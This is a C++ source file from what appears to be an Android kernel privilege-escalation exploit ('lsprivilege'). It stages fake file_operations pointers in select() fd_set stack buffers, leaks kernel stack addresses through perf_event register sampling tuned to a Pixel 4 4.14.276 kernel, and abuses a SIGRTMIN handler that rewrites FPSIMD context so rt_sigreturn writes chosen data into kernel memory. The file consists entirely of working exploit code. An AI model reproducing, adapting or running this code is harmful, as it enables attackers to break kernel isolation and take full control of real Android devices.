#include "route/sigreturn/sigreturn_state.h"

#if defined(__ANDROID__)
#include "common.h"

#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/select.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#include <linux/perf_event.h>
#include <ucontext.h>

#include <atomic>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <ctime>
#include <optional>
#include <string>

namespace lsprivilege::route::sigreturn_stack {
    namespace {
        constexpr uint32_t kFpsimdMagic = 0x46508001U;

        struct FpsimdCtx final {
            uint32_t magic;
            uint32_t size;
            uint32_t fpsr;
            uint32_t fpcr;
            uint8_t vregs[kOverlayBytes];
        };


        uintptr_t text_addr(uint64_t off) {
            return state().image_base + static_cast<uintptr_t>(off);
        }

        void fdset_put_word(fd_set *set, int32_t word, uint64_t value) {
            auto *bits = reinterpret_cast<unsigned long *>(set);
            bits[word] = static_cast<unsigned long>(value);
        }

        struct HolderFds final {
            fd_set in;
            fd_set out;
            fd_set ex;
        };

        void build_holder_sets(HolderFds *sets) {
            FD_ZERO(&sets->in);
            FD_ZERO(&sets->out);
            FD_ZERO(&sets->ex);
            uint64_t words[kHolderWords] = {};
            words[kFopsWordRead] =
                    text_addr(state().layout.configfs_read_off.value_or(0));
            words[kFopsWordWrite] =
                    text_addr(state().layout.configfs_write_off.value_or(0));
            words[kFopsWordIoctl] =
                    text_addr(state().layout.ashmem_ioctl_off.value_or(0));
            words[kFopsWordCompatIoctl] =
                    text_addr(state().layout.ashmem_compat_ioctl_off.value_or(0));
            words[kFopsWordMmap] =
                    text_addr(state().layout.ashmem_mmap_off.value_or(0));
            words[kFopsWordOpen] =
                    text_addr(state().layout.ashmem_open_off.value_or(0));
            words[kFopsWordRelease] =
                    text_addr(state().layout.ashmem_release_off.value_or(0));
            for (int32_t word = 0; word < kHolderWords; word++) {
                fd_set *set = word < kHolderWordsPerSet
                                  ? &sets->in
                                  : (word < 2 * kHolderWordsPerSet ? &sets->out
                                                                   : &sets->ex);
                fdset_put_word(set, word % kHolderWordsPerSet, words[word]);
            }
        }

        void dup_holder_fds(HolderFds *sets, int32_t read_fd) {
            const int32_t high = fcntl(read_fd, F_DUPFD, kHolderNfds + 128);
            if (high < 0) return;
            for (int32_t fd = 0; fd < kHolderNfds; fd++) {
                if (FD_ISSET(fd, &sets->in) || FD_ISSET(fd, &sets->out) ||
                    FD_ISSET(fd, &sets->ex)) {
                    dup2(high, fd);
                }
            }
            close(high);
            dup2(read_fd, kHolderNfds - 1);
            FD_SET(kHolderNfds - 1, &sets->ex);
        }

        struct PerfSampler final {
            int32_t fd = -1;
            void *mapped = nullptr;
            size_t map_size = 0;
            perf_event_mmap_page *meta = nullptr;
            char *data = nullptr;
            size_t data_size = 0;
            long page = 0;
        };

        bool perf_open(PerfSampler *sampler, pid_t tid, uint64_t sample_period,
                       bool regs) {
            perf_event_attr attr{};
            attr.type = PERF_TYPE_SOFTWARE;
            attr.size = sizeof(attr);
            attr.config = PERF_COUNT_SW_CPU_CLOCK;
            attr.sample_period = sample_period;
            attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID |
                               (regs ? PERF_SAMPLE_REGS_INTR : 0);
            if (regs) attr.sample_regs_intr = (1ULL << 32) - 1;
            attr.disabled = 1;
            attr.exclude_user = 1;
            attr.exclude_kernel = 0;
            sampler->fd = static_cast<int32_t>(syscall(
                __NR_perf_event_open, &attr, tid, -1, -1, PERF_FLAG_FD_CLOEXEC));
            if (sampler->fd < 0) return false;
            sampler->page = sysconf(_SC_PAGESIZE);
            if (sampler->page <= 0) return false;
            sampler->map_size = static_cast<size_t>(sampler->page) * 65;
            sampler->mapped = mmap(nullptr, sampler->map_size, PROT_READ | PROT_WRITE,
                                   MAP_SHARED, sampler->fd, 0);
            if (sampler->mapped == MAP_FAILED) {
                sampler->mapped = nullptr;
                close(sampler->fd);
                sampler->fd = -1;
                return false;
            }
            sampler->meta = static_cast<perf_event_mmap_page *>(sampler->mapped);
            sampler->data = static_cast<char *>(sampler->mapped) + sampler->page;
            sampler->data_size = static_cast<size_t>(sampler->page) * 64;
            ioctl(sampler->fd, PERF_EVENT_IOC_RESET, 0);
            ioctl(sampler->fd, PERF_EVENT_IOC_ENABLE, 0);
            return true;
        }

        void perf_close(PerfSampler *sampler) {
            if (sampler->mapped) munmap(sampler->mapped, sampler->map_size);
            if (sampler->fd >= 0) close(sampler->fd);
            *sampler = PerfSampler{};
        }

        void perf_disable(PerfSampler *sampler) {
            if (sampler->fd >= 0) ioctl(sampler->fd, PERF_EVENT_IOC_DISABLE, 0);
        }

        struct PerfSample final {
            uint64_t ip;
            uint64_t tid;
            uint64_t abi;
            uint64_t regs[32];
        };

        bool sample_next(PerfSampler *sampler, char **cursor, char *end,
                         PerfSample *out, size_t *regs_n) {
            char *p = *cursor;
            while (p + sizeof(perf_event_header) <= end) {
                auto *header = reinterpret_cast<perf_event_header *>(p);
                if (header->size < sizeof(*header) || p + header->size > end)
                    return false;
                if (header->type == PERF_RECORD_SAMPLE) {
                    char *q = p + sizeof(*header);
                    char *e = p + header->size;
                    if (q + 16 > e) return false;
                    memcpy(&out->ip, q, 8);
                    q += 8;
                    memcpy(&out->tid, q, 8);
                    q += 8;
                    *regs_n = 0;
                    if ((header->size - sizeof(*header)) >= 24) {
                        memcpy(&out->abi, q, 8);
                        q += 8;
                        const size_t n = static_cast<size_t>(e - q) / 8;
                        *regs_n = n < 32 ? n : 32;
                        memcpy(out->regs, q, *regs_n * 8);
                    }
                    *cursor = p + header->size;
                    return true;
                }
                p += header->size;
            }
            return false;
        }

        uintptr_t holder_perf_leak() {
            HolderFds sets{};
            const uintptr_t table = 0;
            (void) table;
            struct timeval zero{};
            for (int32_t round = 0; round < 8; round++) {
                PerfSampler sampler{};
                if (!perf_open(&sampler, 0, 100, true)) return 0;
                for (int32_t i = 0; i < 20000; i++) {
                    build_holder_sets(&sets);
                    select(kHolderNfds, &sets.in, &sets.out, &sets.ex, &zero);
                }
                perf_disable(&sampler);
                const uint64_t head = sampler.meta->data_head;
                __sync_synchronize();
                const uint64_t tail = sampler.meta->data_tail;
                const size_t used = head - tail > sampler.data_size
                                        ? sampler.data_size
                                        : static_cast<size_t>(head - tail);
                char *p = sampler.data + (tail & (sampler.data_size - 1));
                char *end = p + used;
                uintptr_t cand[kHolderCandidates]{};
                int32_t nc = 0;
                PerfSample sample{};
                size_t regs_n = 0;
                while (sample_next(&sampler, &p, end, &sample, &regs_n) &&
                       nc < kHolderCandidates) {
                    if (regs_n < 32) continue;
                    uintptr_t c = 0;
                    const uintptr_t sp = sample.regs[31];
                    const uintptr_t x19 = sample.regs[19];
                    const uintptr_t gf = text_addr(state().layout.holder_get_fd_set_off.value_or(0));
                    const uintptr_t cs = text_addr(state().layout.holder_core_select_off.value_or(0));
                    const uintptr_t ds = text_addr(state().layout.holder_do_select_off.value_or(0));
                    /* Pixel 4 4.14.276 stack geometry:
                     *  - get_fd_set():        x19 = destination fd_set buffer
                     *  - core_sys_select():   small fd_set buffer at sp + 0x50
                     *  - do_select():         x29 = core_sp - 0x60, so the same
                     *                         buffer is x29 + 0xb0 */
                    (void) x19;
                    if (sample.ip >= gf && sample.ip < gf + 0xe8) {
                        c = sample.regs[19];
                    } else if (sample.ip >= cs + 0x20 && sample.ip < cs + 0x300) {
                        c = sp + 0x50;
                    } else if (sample.ip >= ds + 0x20 && sample.ip < ds + 0x800) {
                        c = sample.regs[29] + 0xb0;
                    }
                    if (c && (c & 7) == 0 && is_kernel_ptr(c)) cand[nc++] = c;
                }
                int32_t best_votes = 0;
                uintptr_t best = 0;
                for (int32_t i = 0; i < nc; i++) {
                    int32_t votes = 0;
                    for (int32_t j = 0; j < nc; j++) {
                        if (cand[j] == cand[i]) votes++;
                    }
                    if (votes > best_votes) {
                        best_votes = votes;
                        best = cand[i];
                    }
                }
                munmap(sampler.mapped, sampler.map_size);
                close(sampler.fd);
                if (best_votes >= kHolderVoteMin) {
                    pr_info("sigreturn holder samples=%d votes=%d sf=%016zx\n", nc,
                            best_votes, static_cast<size_t>(best));
                    return best;
                }
            }
            return 0;
        }

        void *holder_thread(void *) {
            sigset_t all{};
            sigfillset(&all);
            pthread_sigmask(SIG_BLOCK, &all, nullptr);
            int32_t raw[2]{};
            if (pipe(raw) != 0) return nullptr;
            const int32_t rd = fcntl(raw[0], F_DUPFD, kHolderNfds + 256);
            const int32_t wr = fcntl(raw[1], F_DUPFD, kHolderNfds + 257);
            close(raw[0]);
            close(raw[1]);
            if (rd < 0 || wr < 0) {
                if (rd >= 0) close(rd);
                if (wr >= 0) close(wr);
                return nullptr;
            }
            state().holder_block_fd = rd;
            HolderFds sets{};
            build_holder_sets(&sets);
            dup_holder_fds(&sets, rd);
            const uintptr_t sf = holder_perf_leak();
            if (!sf) {
                pr_error("sigreturn holder could not locate select stack\n");
                close(rd);
                close(wr);
                return nullptr;
            }
            state().holder_table.store(sf);
            for (;;) {
                build_holder_sets(&sets);
                select(kHolderNfds, &sets.in, &sets.out, &sets.ex, nullptr);
            }
        }

        bool start_holder_impl() {
            if (state().holder_table.load()) return true;
            if (state().holder_started.exchange(1)) return false;
            pthread_t thread{};
            if (pthread_create(&thread, nullptr, holder_thread, nullptr) != 0) {
                state().holder_started.store(0);
                return false;
            }
            pthread_detach(thread);
            for (int32_t i = 0; i < 60000 && !state().holder_table.load(); i++) {
                usleep(1000);
            }
            return state().holder_table.load() != 0;
        }

        void sigreturn_handler(int, siginfo_t *, void *ucv) {
            auto *uc = static_cast<ucontext_t *>(ucv);
            auto *base = reinterpret_cast<unsigned char *>(
                &uc->uc_mcontext.__reserved[0]);
            const size_t limit = sizeof(uc->uc_mcontext.__reserved);
            for (size_t off = 0; off + 8 <= limit; off += 8) {
                uint32_t magic = 0;
                uint32_t size = 0;
                memcpy(&magic, base + off, 4);
                memcpy(&size, base + off + 4, 4);
                if (magic == kFpsimdMagic && size >= 0x210) {
                    auto *fp = reinterpret_cast<FpsimdCtx *>(base + off);
                    memcpy(fp->vregs, state().overlay, kOverlayBytes);
                    return;
                }
            }
        }

        void sigreturn_install_impl() {
            struct sigaction sa {};
            sa.sa_sigaction = sigreturn_handler;
            sa.sa_flags = SA_SIGINFO;
            sigemptyset(&sa.sa_mask);
            (void) sigaction(SIGRTMIN, &sa, nullptr);
            /* The app/Shizuku parent may leave the signal blocked across exec;
             * unblock it on the waiter thread that fires and samples. */
            sigset_t set;
            sigemptyset(&set);
            sigaddset(&set, SIGRTMIN);
            (void) pthread_sigmask(SIG_UNBLOCK, &set, nullptr);
        }

        void sigreturn_fire_impl() {
            (void) syscall(SYS_tgkill, getpid(), syscall(SYS_gettid), SIGRTMIN);
        }

        uintptr_t sigprobe_base_impl() {
            PerfSampler sampler{};
            if (!perf_open(&sampler, static_cast<pid_t>(syscall(SYS_gettid)), 1000,
                           true)) {
                pr_warning("sigprobe perf open failed errno=%d\n", errno);
                return 0;
            }
            for (int32_t i = 0; i < 300; i++) sigreturn_fire();
            perf_disable(&sampler);
            const uint64_t head = sampler.meta->data_head;
            __sync_synchronize();
            const uint64_t tail = sampler.meta->data_tail;
            const size_t used = head - tail > sampler.data_size
                                    ? sampler.data_size
                                    : static_cast<size_t>(head - tail);
            char *p = sampler.data + (tail & (sampler.data_size - 1));
            char *end = p + used;
            uintptr_t base = 0;
            const uintptr_t low = text_addr(state().layout.probe_low.value_or(0));
            const uintptr_t high = text_addr(state().layout.probe_high.value_or(0));
            PerfSample sample{};
            size_t regs_n = 0;
            int32_t samples = 0;
            while (sample_next(&sampler, &p, end, &sample, &regs_n)) {
                samples++;
                if (regs_n >= 32 && sample.ip >= low && sample.ip < high) {
                    /* sys_rt_sigreturn's local fpsimd_state.vregs buffer is at
                     * sp + 0x10 on this build. */
                    base = sample.regs[31] + 0x10;
                    break;
                }
            }
            pr_info("sigprobe samples=%d window=%016zx-%016zx base=%016zx\n",
                    samples, static_cast<size_t>(low), static_cast<size_t>(high),
                    static_cast<size_t>(base));
            perf_close(&sampler);
            return base;
        }

    } // namespace

    ChannelState &state() {
        static ChannelState instance;
        return instance;
    }

    bool start_holder() {
        return start_holder_impl();
    }

    void sigreturn_install() {
        sigreturn_install_impl();
    }

    void sigreturn_fire() {
        sigreturn_fire_impl();
    }

    uintptr_t sigprobe_base() {
        return sigprobe_base_impl();
    }
} // namespace lsprivilege::route::sigreturn_stack
#endif
